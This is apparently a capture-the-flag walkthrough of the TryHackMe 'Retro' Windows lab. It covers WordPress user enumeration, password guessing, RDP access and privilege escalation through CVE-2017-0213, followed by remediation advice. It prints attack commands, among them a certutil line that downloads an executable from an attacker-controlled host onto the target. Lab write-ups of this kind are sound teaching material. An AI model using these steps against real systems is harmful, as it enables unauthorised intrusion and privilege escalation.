# Retro — TryHackMe Walkthrough

A walkthrough of the **Retro** room on TryHackMe, covering Windows network reconnaissance, WordPress enumeration, username discovery and password auditing, Remote Desktop access, and Windows privilege escalation through **CVE-2017-0213**.

The target exposes Microsoft IIS 10.0 and Remote Desktop. Web enumeration identifies a WordPress installation under `/retro/`. WPScan is used to enumerate the site and identify the username `Wade`. The report then performs a password-guessing assessment and discovers the lab password, allowing an RDP login. After obtaining a Windows desktop session, the user flag is retrieved.

For privilege escalation, the report transfers and runs WinPEAS. The host is identified as Windows build `14393`, and manual research highlights **CVE-2017-0213**, a Windows COM elevation-of-privilege vulnerability. The report downloads and executes the corresponding proof-of-concept binary, then verifies elevated access and retrieves the root flag.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, credentials, exploit binaries, and flags are lab-specific. Recovered passwords and flag values are not repeated in the README text; some may remain visible in the original evidence screenshots.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Retro |
| Difficulty | Easy |
| Operating System | Windows 10 / Windows build 14393 (as identified in the report) |
| Machine Type | Windows Boot2Root |
| Primary Services | HTTP (80), RDP (3389) |
| Web Server | Microsoft IIS 10.0 |
| Web Application | WordPress |
| WordPress Path | `/retro/` |
| Initial Access | RDP using discovered WordPress-associated credentials |
| User Account | `Wade` |
| Privilege Escalation | Windows COM elevation of privilege |
| Privilege Escalation CVE | CVE-2017-0213 |
| Enumeration Tool | WinPEAS |
| Final Access | Administrator-level access |

## Scope

The assessment covers exposed HTTP and RDP services, WordPress directory and user enumeration, password auditing against the discovered WordPress username, RDP authentication, retrieval of the user flag, local Windows enumeration with WinPEAS, validation of the Windows build, research into CVE-2017-0213, execution of the relevant proof of concept, and retrieval of the root flag.

## Objectives

- Enumerate exposed TCP ports and identify service versions.
- Discover the WordPress installation under `/retro/`.
- Enumerate WordPress users and identify the `Wade` account.
- Perform an authorized password audit against the discovered username.
- Use the recovered lab credentials to establish an RDP session.
- Retrieve the user flag from the Windows desktop.
- Transfer and execute WinPEAS for local privilege enumeration.
- Identify the Windows build and research relevant privilege-escalation vulnerabilities.
- Investigate CVE-2017-0213 as a possible local elevation-of-privilege path.
- Transfer and execute the corresponding proof-of-concept binary.
- Verify elevated access and retrieve the root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `IIS` · `WordPress` · `WPScan` · `Password Auditing` · `RDP` · `xfreerdp` · `WinPEAS` · `Windows Enumeration` · `Windows COM` · `CVE-2017-0213` · `Python HTTP Server` · `PowerShell`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Identify IIS 10.0 and RDP
        |
        v
Gobuster discovers /retro/
        |
        v
Identify WordPress
        |
        v
WPScan enumeration
        |
        v
Discover WordPress username: Wade
        |
        v
Password audit identifies lab credential
        |
        v
Authenticate through RDP
        |
        v
Retrieve user.txt
        |
        v
Transfer and run WinPEAS
        |
        v
Identify Windows build 14393
        |
        v
Research CVE-2017-0213
        |
        v
Transfer and execute proof of concept
        |
        v
Elevated Windows access
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with service and version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies Microsoft IIS 10.0 on port `80` and Microsoft Remote Desktop on port `3389`.

| Port | Service | Observation |
|---|---|---|
| 80 | HTTP | Microsoft IIS 10.0 |
| 3389 | RDP | Microsoft Terminal Services |

The Nmap output also identifies the target as `RETRO` and provides Windows host information. The HTTP service is the initial enumeration target.

![Retro walkthrough evidence 01](assets/retro-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web root using Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

The report discovers the `/retro/` directory. This path hosts the WordPress application and becomes the focus of the web enumeration stage.

![Retro walkthrough evidence 02](assets/retro-stage-02.png)

### 3. Identify the WordPress Login

Browse to the discovered WordPress path:

```text
http://<TARGET_IP>/retro/
```

The report identifies the WordPress login page. This confirms the application platform and provides an endpoint for further enumeration.

![Retro walkthrough evidence 03](assets/retro-stage-03.png)

### 4. Enumerate WordPress with WPScan

Run WPScan against the discovered WordPress installation:

```bash
wpscan --url http://<TARGET_IP>/retro/ \
  --wp-content-dir wp-content/ \
  -et -ep -eu
```

The report uses WPScan to enumerate WordPress information, including user accounts. The username **`Wade`** is identified and selected for the subsequent password-auditing stage.

![Retro walkthrough evidence 04](assets/retro-stage-04.png)

The enumeration output provides the discovered account information:

![Retro walkthrough evidence 05](assets/retro-stage-05.png)

### 5. Password Audit and Credential Discovery

With the username identified, the report performs a password-guessing assessment against the WordPress login. The password discovered in the lab is then used to authenticate to the target through Remote Desktop.

The original report records the recovered password, but it is intentionally omitted from the README body because this is a public repository. Avoid reusing lab credentials against other systems.

A password audit should be performed only with explicit authorization and appropriate rate limits. In a real environment, use strong unique passwords, MFA, and controls against automated login attempts.

### 6. Establish an RDP Session

Use an RDP client to connect to the target with the discovered lab account:

```bash
xfreerdp /v:<TARGET_IP> /u:Wade /p:'<LAB_PASSWORD>' /cert:ignore
```

The report shows the RDP client establishing a session with the Windows host. Successful login provides an interactive desktop session under the `Wade` account.

![Retro walkthrough evidence 06](assets/retro-stage-06.png)

### 7. Retrieve the User Flag

After connecting through RDP, the report opens a command prompt and navigates to the user's Desktop. The user flag is located in the account's Desktop directory.

A typical command sequence is:

```cmd
cd C:\Users\Wade\Desktop
dir
type user.txt
```

The screenshot records the Windows desktop and command prompt used to access the user flag. The flag value is not repeated in the README text.

![Retro walkthrough evidence 07](assets/retro-stage-07.png)

## Windows Privilege Escalation

### 8. Transfer WinPEAS to the Target

The report starts a simple Python HTTP server on the attacking machine to host the WinPEAS executable:

```bash
python3 -m http.server 80
```

The Windows target retrieves the file from the attacking machine. The report's server log shows the request for `winPEASx64.exe`.

A typical download command is:

```cmd
certutil.exe -urlcache -split -f http://<ATTACKER_IP>/winPEASx64.exe winPEASx64.exe
```

![Retro walkthrough evidence 08](assets/retro-stage-08.png)

### 9. Enumerate the Windows Host with WinPEAS

Run WinPEAS from the Windows target:

```cmd
winPEASx64.exe
```

The report's WinPEAS output identifies multiple potential security findings. It also reports Windows build `14393`, which is used as a starting point for manual vulnerability research.

WinPEAS findings should be treated as leads rather than proof that every listed vulnerability is exploitable. Confirm the operating-system edition, patch level, architecture, and exploit prerequisites before selecting a privilege-escalation technique.

![Retro walkthrough evidence 09](assets/retro-stage-09.png)

### 10. Research CVE-2017-0213

The report manually investigates the Windows build and identifies **CVE-2017-0213**, a Windows COM elevation-of-privilege vulnerability.

The original walkthrough references these supporting resources:

- [Hacking Articles — Retro TryHackMe Walkthrough](https://www.hackingarticles.in/retro-tryhackme-walkthrough/)
- [Medium — Retro TryHackMe Walkthrough](https://medium.com/azkrath/tryhackme-walkthrough-retro-273f8b35a20d)

CVE-2017-0213 is a local privilege-escalation vulnerability involving Windows COM handling. The report selects a proof-of-concept executable for the lab host after identifying the build.

![Retro walkthrough evidence 10](assets/retro-stage-10.png)

### 11. Host and Download the Proof of Concept

The report uses a temporary web directory on the attacking machine to make the proof-of-concept executable available to the Windows target. The screenshot shows a directory listing containing the executable.

The report then downloads the binary to the target and opens it from the Windows desktop. Use only a trusted, reviewed proof of concept in the isolated lab environment.

![Retro walkthrough evidence 11](assets/retro-stage-11.png)

### 12. Execute the Proof of Concept

The report launches the downloaded executable on the Windows target. The following screenshots show the Windows security prompt and the resulting command-line activity.

Kernel and COM privilege-escalation proof-of-concept binaries can behave differently depending on Windows build, architecture, and patch state. Validate the binary's source and compatibility before execution.

![Retro walkthrough evidence 12](assets/retro-stage-12.png)

![Retro walkthrough evidence 13](assets/retro-stage-13.png)

### 13. Verify Elevated Access and Retrieve the Root Flag

The final screenshot shows the elevated command prompt and access to the Administrator Desktop. The report lists the files in the directory and reads `root.txt`.

A verification workflow is:

```cmd
whoami
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final evidence demonstrates access to the root flag location. The original report's screenshots are preserved in the repository for the detailed visual evidence.

![Retro walkthrough evidence 14](assets/retro-stage-14.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| WordPress login exposed | Informational | Provides an externally reachable authentication surface |
| Discoverable WordPress username | Medium | Reduces uncertainty during targeted password attacks |
| Weak/recoverable password | High | Enables access to the associated account and RDP in the lab |
| RDP accessible from the network | Medium | Exposes an interactive Windows login service |
| Windows build vulnerable to CVE-2017-0213 | High | May allow a local user to elevate privileges |
| Proof-of-concept execution obtains elevated access | Critical | Demonstrates compromise of the Windows host |

## Remediation Recommendations

- Keep Windows fully patched and apply the security update addressing CVE-2017-0213.
- Upgrade unsupported Windows versions and maintain a defined patch-management process.
- Restrict RDP access to trusted networks or a secure remote-access gateway.
- Enforce Network Level Authentication and multi-factor authentication for remote access.
- Use strong, unique passwords and block commonly used or breached passwords.
- Apply rate limiting, lockout controls, and monitoring to WordPress authentication.
- Keep WordPress core, themes, and plugins updated.
- Limit public exposure of user enumeration and unnecessary WordPress endpoints.
- Use least-privilege accounts for day-to-day activity.
- Monitor suspicious executable downloads, process launches, and privilege-escalation behavior.
- Validate endpoint protection coverage and investigate unexpected elevation events.

## References

- [TryHackMe — Retro](https://tryhackme.com/room/retro)
- [NVD — CVE-2017-0213](https://nvd.nist.gov/vuln/detail/CVE-2017-0213)
- [Microsoft Security Update Guide](https://msrc.microsoft.com/update-guide/)
- [WPScan Documentation](https://github.com/wpscanteam/wpscan)
- [Gobuster](https://github.com/OJ/gobuster)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Hacking Articles — Retro Walkthrough](https://www.hackingarticles.in/retro-tryhackme-walkthrough/)
- [Medium — Retro Walkthrough](https://medium.com/azkrath/tryhackme-walkthrough-retro-273f8b35a20d)

---

*All 14 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, Gobuster directory enumeration, WordPress login page, WPScan startup, WPScan user-enumeration output, RDP connection, user-flag evidence, Python HTTP server transfer log, web directory listing, WinPEAS findings, proof-of-concept download listing, Windows security prompt, exploit execution window, and final elevated command prompt with root-flag evidence. Commands use placeholders for target and callback addresses. The original screenshots may display lab-specific credential or flag values.*
